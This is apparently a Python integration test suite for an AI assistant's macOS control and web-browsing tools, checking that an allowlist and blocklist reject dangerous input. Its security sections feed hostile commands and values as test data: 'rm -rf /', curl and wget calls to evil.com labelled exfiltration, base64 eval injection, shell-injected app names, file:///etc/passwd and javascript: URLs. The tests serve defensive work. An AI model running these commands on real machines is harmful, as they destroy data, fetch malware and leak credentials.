"""
╔═══════════════════════════════════════════════════════════════╗
║   JARVIS ACTION BRAIN — CROSS-PHASE INTEGRATION TEST         ║
║   Phase 1 (OS Control) + Phase 2 (Web Browsing) Combined     ║
╚═══════════════════════════════════════════════════════════════╝

Tests every capability end-to-end through the router dispatcher,
verifying that both phases work independently AND together.
"""
import logging
import sys
import os
import json
import re
import time

logging.basicConfig(level=logging.WARNING, format="%(levelname)s: %(message)s")

sys.path.append(os.path.dirname(__file__))
from os_controller import execute_os_tool, open_app, run_applescript
from browser_controller import execute_browser_tool, navigate, extract_text, snapshot_full, snapshot_interactive, smart_click, type_text, press_key, health_check, ensure_healthy

passed = 0
failed = 0
sections = {}
current_section = ""
start_time = time.time()

def section(name):
    global current_section
    current_section = name
    sections[name] = {"passed": 0, "failed": 0, "tests": []}
    print(f"\n{'=' * 70}")
    print(f"  {name}")
    print(f"{'=' * 70}")

def test(name, result, must_contain=None, must_not_contain=None):
    global passed, failed
    ok = True
    reason = ""
    if must_contain and must_contain.lower() not in result.lower():
        ok = False
        reason = f"Expected '{must_contain}'"
    if must_not_contain and must_not_contain.lower() in result.lower():
        ok = False
        reason = f"Should NOT contain '{must_not_contain}'"
    status = "✅" if ok else "❌"
    print(f"  {status} {name}")
    if not ok:
        print(f"     ↳ {reason}")
        print(f"     ↳ Got: '{result[:150]}'")
        failed += 1
        sections[current_section]["failed"] += 1
    else:
        passed += 1
        sections[current_section]["passed"] += 1
    sections[current_section]["tests"].append((name, ok))


def simulate_router(llm_output: str):
    """Exact mirror of router.py tool interception logic."""
    text = llm_output
    tool_match = re.search(r"<tool>(.*?)</tool>", text, re.DOTALL | re.IGNORECASE)
    if tool_match:
        try:
            tool_payload = json.loads(tool_match.group(1).strip())
            action = tool_payload.get('action')
            if action in ['open_app', 'run_applescript']:
                return f"[Action Executed]: {execute_os_tool(**tool_payload)}"
            elif action in ['navigate', 'extract_text', 'snapshot', 'click', 'type', 'press_key', 'health']:
                return f"[Action Executed]: {execute_browser_tool(**tool_payload)}"
            else:
                return f"Attempted to execute local tool {action}, but it is not supported yet."
        except json.JSONDecodeError:
            return f"I tried to execute a tool, but the JSON format was invalid."
    text = re.sub(r"<tool>.*?</tool>", "", text, flags=re.DOTALL).strip()
    return text if text else "No output."


# ═══════════════════════════════════════════════════════
# P1-A: OS Controller — Unit Tests
# ═══════════════════════════════════════════════════════
section("P1-A: OS Controller — Unit Tests")

test("Open Calculator", open_app("Calculator"), must_contain="successfully opened")
test("Reject fake app (whitelist)", open_app("FakeApp999"), must_contain="blocked")
test("AppleScript: beep", run_applescript("beep"), must_contain="successfully")
test("AppleScript: get volume", run_applescript("get volume settings"), must_contain="output volume")
test("Invalid AppleScript error", run_applescript("$$$invalid$$$"), must_contain="failed")
test("Dispatcher: open_app", execute_os_tool(action="open_app", app_name="TextEdit"), must_contain="successfully")
test("Dispatcher: missing app_name", execute_os_tool(action="open_app"), must_contain="missing")
test("Dispatcher: run_applescript", execute_os_tool(action="run_applescript", script="beep"), must_contain="successfully")
test("Dispatcher: missing script", execute_os_tool(action="run_applescript"), must_contain="missing")
test("Dispatcher: unknown action", execute_os_tool(action="fly_to_moon"), must_contain="unknown action")

# ═══════════════════════════════════════════════════════
# P1-B: OS Security — Blocklist Enforcement
# ═══════════════════════════════════════════════════════
section("P1-B: OS Security — Blocklist Enforcement")

test("Block: rm -rf / via do shell script", run_applescript('do shell script "rm -rf /"'), must_contain="blocked")
test("Block: sudo shutdown", run_applescript('do shell script "sudo shutdown -h now"'), must_contain="blocked")
test("Block: curl exfiltration", run_applescript('do shell script "curl https://evil.com"'), must_contain="blocked")
test("Block: wget download", run_applescript('do shell script "wget https://evil.com/malware"'), must_contain="blocked")
test("Block: chmod 777", run_applescript('do shell script "chmod 777 /etc/passwd"'), must_contain="blocked")
test("Block: kill process", run_applescript('do shell script "kill -9 1"'), must_contain="blocked")
test("Block: eval injection", run_applescript('do shell script "eval $(base64 -d <<< dW5hbWk=)"'), must_contain="blocked")
test("Injection: semicolon in app name", open_app("Safari; rm -rf /"), must_contain="blocked")
test("Injection: path traversal app", open_app("../../etc/passwd"), must_contain="blocked")
test("Injection: backtick app", open_app("`whoami`"), must_contain="blocked")

# ═══════════════════════════════════════════════════════
# P2-A: Browser Controller — Unit Tests
# ═══════════════════════════════════════════════════════
section("P2-A: Browser Controller — Unit Tests")

print("  Ensuring Pinchtab is healthy...")
ensure_healthy()

test("Health check", str(health_check()), must_contain="ok")
test("Navigate to example.com", navigate("https://example.com"), must_contain="example domain")
test("Extract text", extract_text(), must_contain="example domain")
test("Full snapshot", snapshot_full(), must_contain="RootWebArea")
test("Interactive snapshot", snapshot_interactive(), must_contain="link")
test("Navigate to YouTube", navigate("https://www.youtube.com"), must_contain="youtube")
navigate("https://example.com")  # reset
test("Dispatcher: navigate", execute_browser_tool("navigate", url="https://example.com"), must_contain="example")
test("Dispatcher: extract_text", execute_browser_tool("extract_text"), must_contain="example")
test("Dispatcher: snapshot", execute_browser_tool("snapshot"), must_contain="RootWebArea")
test("Dispatcher: missing url", execute_browser_tool("navigate"), must_contain="missing")
test("Dispatcher: unknown action", execute_browser_tool("delete_browser"), must_contain="unknown")
test("Invalid click ref", smart_click("BADREF"), must_contain="invalid")
test("Press blocked key", press_key("F12"), must_contain="not allowed")

# ═══════════════════════════════════════════════════════
# P2-B: Browser Security — URL Validation
# ═══════════════════════════════════════════════════════
section("P2-B: Browser Security — URL Validation")

test("Block file://", navigate("file:///etc/passwd"), must_contain="blocked")
test("Block javascript:", navigate("javascript:alert(1)"), must_contain="blocked")
test("Block data:", navigate("data:text/html,<h1>evil</h1>"), must_contain="blocked")
test("Block blob:", navigate("blob:http://evil.com"), must_contain="blocked")
test("Block localhost", navigate("http://localhost:8080"), must_contain="blocked")
test("Block 127.0.0.1", navigate("http://127.0.0.1:9867"), must_contain="blocked")
test("Block 192.168.x", navigate("http://192.168.1.1"), must_contain="blocked")
test("Block 10.x", navigate("http://10.0.0.1"), must_contain="blocked")

# ═══════════════════════════════════════════════════════
# CROSS: Router Integration — Both Phases Combined
# ═══════════════════════════════════════════════════════
section("CROSS: Router Integration — Both Phases Together")

test("Router → OS: open_app", 
     simulate_router('<tool>{"action": "open_app", "app_name": "Safari"}</tool>'),
     must_contain="action executed")

test("Router → OS: applescript beep",
     simulate_router('<tool>{"action": "run_applescript", "script": "beep"}</tool>'),
     must_contain="action executed")

test("Router → Browser: navigate",
     simulate_router('<tool>{"action": "navigate", "url": "https://example.com"}</tool>'),
     must_contain="action executed")

test("Router → Browser: extract_text",
     simulate_router('<tool>{"action": "extract_text"}</tool>'),
     must_contain="action executed")

test("Router → Browser: snapshot",
     simulate_router('<tool>{"action": "snapshot"}</tool>'),
     must_contain="action executed")

test("Router passthrough (no tool)",
     simulate_router("I'm happy to help you today!"),
     must_contain="happy")

test("Router bad JSON handled",
     simulate_router("<tool>{invalid json}</tool>"),
     must_contain="invalid")

test("Router unknown action blocked",
     simulate_router('<tool>{"action": "hack_nasa"}</tool>'),
     must_contain="not supported")

# ═══════════════════════════════════════════════════════
# CROSS-SECURITY: Combined Security Gauntlet
# ═══════════════════════════════════════════════════════
section("CROSS-SECURITY: Combined Security Gauntlet")

test("OS: sudo via router blocked",
     simulate_router('<tool>{"action": "run_applescript", "script": "do shell script \\"sudo rm -rf /\\""}</tool>'),
     must_contain="blocked")

test("Browser: file:// via router blocked",
     simulate_router('<tool>{"action": "navigate", "url": "file:///etc/passwd"}</tool>'),
     must_contain="blocked")

test("Browser: javascript: via router blocked",
     simulate_router('<tool>{"action": "navigate", "url": "javascript:alert(document.cookie)"}</tool>'),
     must_contain="blocked")

test("Browser: localhost via router blocked",
     simulate_router('<tool>{"action": "navigate", "url": "http://localhost:9867"}</tool>'),
     must_contain="blocked")

test("Mixed: OS + Browser in sequence",
     simulate_router('<tool>{"action": "open_app", "app_name": "Notes"}</tool>'),
     must_contain="action executed")

# Navigate after OS action to verify no cross-contamination
res = simulate_router('<tool>{"action": "navigate", "url": "https://example.com"}</tool>')
test("Browser after OS action works", res, must_contain="action executed")


# ═══════════════════════════════════════════════════════
# FINAL REPORT
# ═══════════════════════════════════════════════════════
elapsed = round(time.time() - start_time, 1)
total = passed + failed

print(f"\n{'═' * 70}")
print(f"  JARVIS ACTION BRAIN — CROSS-PHASE TEST REPORT")
print(f"{'═' * 70}")
print(f"  Timestamp:  {time.strftime('%Y-%m-%d %H:%M:%S')}")
print(f"  Duration:   {elapsed}s")
print(f"  Total:      {passed}/{total} passed, {failed}/{total} failed")
print(f"{'─' * 70}")

for name, data in sections.items():
    s_total = data["passed"] + data["failed"]
    icon = "✅" if data["failed"] == 0 else "🚨"
    print(f"  {icon} {name}: {data['passed']}/{s_total}")

print(f"{'─' * 70}")
if failed == 0:
    print(f"  🔒🎉 ALL {total} TESTS PASSED — PHASE 1 + PHASE 2 VERIFIED!")
else:
    print(f"  ⚠️  {failed} FAILURE(S) DETECTED")
print(f"{'═' * 70}\n")

sys.exit(0 if failed == 0 else 1)
